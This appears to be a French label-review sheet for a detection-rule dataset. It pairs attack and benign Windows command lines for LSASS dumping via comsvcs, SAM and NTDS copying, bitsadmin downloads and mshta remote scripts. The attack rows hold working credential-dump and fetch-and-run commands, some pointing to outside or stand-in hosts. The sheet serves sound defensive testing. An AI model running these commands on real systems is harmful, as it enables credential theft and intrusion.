# Relecture des étiquettes : lot test

Si une étiquette est fausse, corrigez le fichier dans `data/scenarios/` puis relancez `python -m sigmaforge.dataset`.

**À relire par la personne qui n'écrit pas les règles adaptées.**

## T1003.001 : Copie de la mémoire de LSASS par comsvcs

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `rundll32.exe C:\Windows\System32\comsvcs.dll #24 620 C:\Users\Public\log.txt full` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `NT AUTHORITY\SYSTEM` | Numéro 24 séparé par une espace, sortie en .txt. |
| ATTAQUE | synthetic | `r.exe C:\Windows\System32\comsvcs.dll, MiniDump 688 C:\Users\Public\a.dmp full` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | rundll32 copié sous un autre nom. |
| ATTAQUE | synthetic | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 756 \\203.0.113.5\s\l.dmp full` | `C:\Windows\System32\wbem\WmiPrvSE.exe` | `NT AUTHORITY\SYSTEM` | Copie envoyée sur un partage distant, lancée par WMI. |
| ATTAQUE | synthetic | `"C:\Windows\System32\rundll32.exe" comsvcs.dll , MiniDump 804 C:\Windows\Tasks\t.tmp full` | `C:\Windows\System32\cmd.exe` | `NT AUTHORITY\SYSTEM` | Espacement différent autour de la virgule. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\shell32.dll,OpenAs_RunDLL C:\Users\a.martin\Documents\plan.xyz` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Fenêtre « Ouvrir avec ». |
| normal | synthetic | `rundll32.exe dfshim.dll,ShOpenVerbApplication https://apps.corp.local/rh/rh.application` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Application interne ClickOnce. |
| normal | synthetic | `tasklist /m comsvcs.dll` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Liste des programmes qui utilisent cette DLL. |
| normal | synthetic | `cmd.exe /c dir C:\Windows\System32\comsvcs.dll` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_dupont` | Simple vérification du fichier. |

## T1003.002 : Copie de la base SAM par reg.exe

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | sigmahq | `reg  export HKLM\sam C:\Users\frack113\AppData\Local\Temp\sam` | `C:\Windows\System32\cmd.exe` | `SigmaCatchVm\frack113` | Vraie exécution : export au lieu de save. |
| ATTAQUE | otrf | `reg  save HKLM\SYSTEM C:\Windows\Temp\SYSTEM_HIVE` | `C:\Windows\System32\cmd.exe` | `PANDALAB\Administrator` | Vraie attaque : ruche SYSTEM, copiée pendant un vol de NTDS. |
| ATTAQUE | synthetic | `r.exe save HKLM\SAM C:\Users\Public\s` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | reg.exe copié sous un autre nom. |
| ATTAQUE | synthetic | `reg.exe save "HKLM\SECURITY" \\203.0.113.5\s\sec /y` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `NT AUTHORITY\SYSTEM` | Copie envoyée sur un partage distant. |
| normal | synthetic | `reg save HKLM\SOFTWARE\Fabrikam E:\Sauvegardes\fabrikam.hiv` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Sauvegarde d'un logiciel. |
| normal | synthetic | `reg export HKCU\Software\Classes classes.reg` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | Export de réglages personnels. |
| normal | synthetic | `reg add HKLM\SYSTEM\CurrentControlSet\Services\Contoso /v Start /t REG_DWORD /d 2 /f` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Écriture sous SYSTEM, aucune copie. |
| normal | synthetic | `reg save HKLM\SYSTEM E:\Sauvegardes\system.hiv /y` | `C:\Program Files\Contoso Backup\agent.exe` | `CORP\svc_backup` | Sauvegarde légitime : seul le contexte change. |

## T1003.003 : Copie de la base NTDS par ntdsutil

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `n.exe "ac i ntds" "ifm" "create full C:\Users\Public\b" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | ntdsutil copié sous un autre nom. |
| ATTAQUE | synthetic | `ntdsutil.exe "ac i ntds" "ifm" "create full C:\PerfLogs\1" q q` | `C:\Windows\System32\wbem\WmiPrvSE.exe` | `NT AUTHORITY\SYSTEM` | Lancé à distance par WMI. |
| ATTAQUE | synthetic | `ntdsutil "activate instance ntds" "ifm" "create sysvol full C:\Users\Public\Documents\s" q q` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_dupont` | Copie avec SYSVOL vers un dossier public. |
| ATTAQUE | synthetic | `ntdsutil "ac i ntds" "ifm" "cr fu C:\Windows\Tasks\w" q q` | `C:\Windows\System32\cmd.exe` | `NT AUTHORITY\SYSTEM` | Abréviations courtes, dossier inhabituel. |
| normal | synthetic | `ntdsutil "activate instance ntds" "semantic database analysis" go quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Contrôle de la cohérence de la base. |
| normal | synthetic | `ntdsutil "activate instance ntds" files integrity quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Contrôle de l'intégrité de la base. |
| normal | synthetic | `ntdsutil snapshot "list all" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Liste des instantanés. |
| normal | synthetic | `ntdsutil "activate instance ntds" ifm "create full E:\IFM\DC-Lyon" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | IFM légitime : seul le dossier change. |

## T1197 : Téléchargement par bitsadmin

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | sigmahq | `bitsadmin  /transfer n https://12.34.45.67/calc.dll C:\Users\Public\calc.dll` | `?` | `swachchhanda\xodih` | Vraie exécution : DLL demandée à une adresse IP. |
| ATTAQUE | sigmahq | `bitsadmin  /transfer n https://www.atomicredteam.io/atomic-red-team/atomics/T1218.011 hello.html` | `?` | `swachchhanda\xodih` | Vraie exécution : page demandée à un site externe. |
| ATTAQUE | sigmahq | `bitsadmin  /transfer n https://github.com/redcanaryco/atomic-red-team/raw/master/atomics/T1047/bin/calc.dll C:\Users\xodih\AppData\Local\Temp\calc.dll` | `C:\Windows\System32\cmd.exe` | `swachchhanda\xodih` | Vraie exécution : DLL demandée à GitHub, vers Temp. |
| ATTAQUE | synthetic | `svc.exe /transfer upd http://198.51.100.7/x.exe C:\Users\Public\x.exe` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | bitsadmin copié sous un autre nom : seul OriginalFileName le trahit. |
| normal | synthetic | `bitsadmin /monitor /refresh 5` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Suivi des transferts. |
| normal | synthetic | `bitsadmin /util /version` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Affichage de la version. |
| normal | synthetic | `bitsadmin /transfer export /upload /priority normal http://sauvegarde.corp.local/in/rapport.zip D:\Exports\rapport.zip` | `C:\Windows\System32\cmd.exe` | `CORP\svc_backup` | Envoi d'un rapport vers un serveur interne. |
| normal | synthetic | `bitsadmin /transfer pilotes /download /priority foreground http://deploy.corp.local/pilotes/imprimante.cab C:\Windows\Temp\imprimante.cab` | `C:\Windows\System32\cmd.exe` | `NT AUTHORITY\SYSTEM` | Pilote téléchargé depuis le serveur interne. |

## T1218.005 : Exécution de script par mshta

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | otrf | `mshta.exe  javascript:a=(GetObject('script:https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.005/src/mshta.sct')).Exec();close();` | `C:\Windows\System32\cmd.exe` | `WORKSTATION5\wardog` | Vraie attaque : JavaScript qui charge un script distant. |
| ATTAQUE | otrf | `"C:\windows\system32\mshta.exe" "C:\Users\wardog\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\T1218.005.hta"` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `WORKSTATION5\wardog` | Vraie attaque : HTA placé dans le dossier de démarrage. |
| ATTAQUE | synthetic | `MSHTA HTTPS://example.net/promo.hta` | `C:\Windows\explorer.exe` | `CORP\a.martin` | HTA distant en HTTPS, en majuscules. |
| ATTAQUE | synthetic | `mshta vbscript:Close(Execute("GetObject(""script:http://198.51.100.7/a.sct"")"))` | `C:\Windows\System32\cmd.exe` | `CORP\a.martin` | VBScript qui charge un script distant. |
| normal | synthetic | `mshta.exe "C:\Program Files\Fabrikam\Inventaire\accueil.hta"` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Écran d'accueil d'un logiciel installé. |
| normal | synthetic | `mshta.exe \\srv-apps.corp.local\deploiement\installer.hta` | `C:\Windows\explorer.exe` | `CORP\adm_dupont` | Assistant d'installation sur un partage interne. |
| normal | synthetic | `findstr /s /i "mshta" C:\Scripts\*.cmd` | `C:\Windows\System32\cmd.exe` | `CORP\adm_dupont` | Recherche du mot mshta dans des scripts. |
| normal | synthetic | `"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" https://intranet.corp.local/doc/mshta.html` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Lecture d'une page de documentation. |

## Bruit de fond commun aux 5 scénarios

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| normal | otrf | `C:\windows\system32\TSTheme.exe -Embedding` | `C:\Windows\System32\svchost.exe` | `THESHIRE\pgustavo` | Session Bureau à distance. |
| normal | otrf | `"C:\Windows\System32\WUDFHost.exe" -HostGUID:{193a1820-d9ac-4997-8c55-be817523f6aa} -IoEventPortName:\UMDFCommunicationPorts\WUDF\HostProcess-d80a8884-7d43-4e5e-8ad2-571c4a1fc1f6 -SystemEventPortName:\UMDFCommunicationPorts\WUDF\HostProcess-3cfaf20f-7bef-4936-b223-536b844bcc8f -IoCancelEventPortName:\UMDFCommunicationPorts\WUDF\HostProcess-f188fd9b-b9cd-4220-8757-81abacc121ab -NonStateChangingEventPortName:\UMDFCommunicationPorts\WUDF\HostProcess-c939f772-72eb-4f35-926a-0afd0f101ca9 -LifetimeId:f24ba4cb-c5d9-441f-a349-07efda5ad05e -DeviceGroupId: -HostArg:0` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\LOCAL SERVICE` | Pilote en mode utilisateur. |
| normal | otrf | `"LogonUI.exe" /flags:0x0 /state0:0xa3c06855 /state1:0x41c64e6d` | `C:\Windows\System32\winlogon.exe` | `NT AUTHORITY\SYSTEM` | Écran de connexion. |
| normal | otrf | `rdpclip` | `C:\Windows\System32\svchost.exe` | `THESHIRE\pgustavo` | Presse-papiers du Bureau à distance. |
| normal | otrf | `taskhostw.exe KEYROAMING` | `C:\Windows\System32\svchost.exe` | `THESHIRE\pgustavo` | Tâche planifiée Windows. |
| normal | otrf | `C:\windows\system32\svchost.exe -k netsvcs -p -s DsmSvc` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\SYSTEM` | Service Windows. |
| normal | otrf | `"C:\windows\system32\backgroundTaskHost.exe" -ServerName:CortanaUI.AppXy7vb4pc2dr3kc93kfc509b1d0arkfb2x.mca` | `C:\Windows\System32\svchost.exe` | `THESHIRE\pgustavo` | Tâche de fond Windows. |
| normal | otrf | `C:\windows\system32\svchost.exe -k LocalSystemNetworkRestricted -s ScDeviceEnum` | `C:\Windows\System32\services.exe` | `NT AUTHORITY\SYSTEM` | Service Windows. |
| normal | otrf | `C:\windows\system32\dxgiadaptercache.exe` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\SYSTEM` | Cache graphique Windows. |
| normal | otrf | `gpupdate.exe /target:user` | `C:\Windows\System32\svchost.exe` | `NT AUTHORITY\NETWORK SERVICE` | Mise à jour des stratégies. |
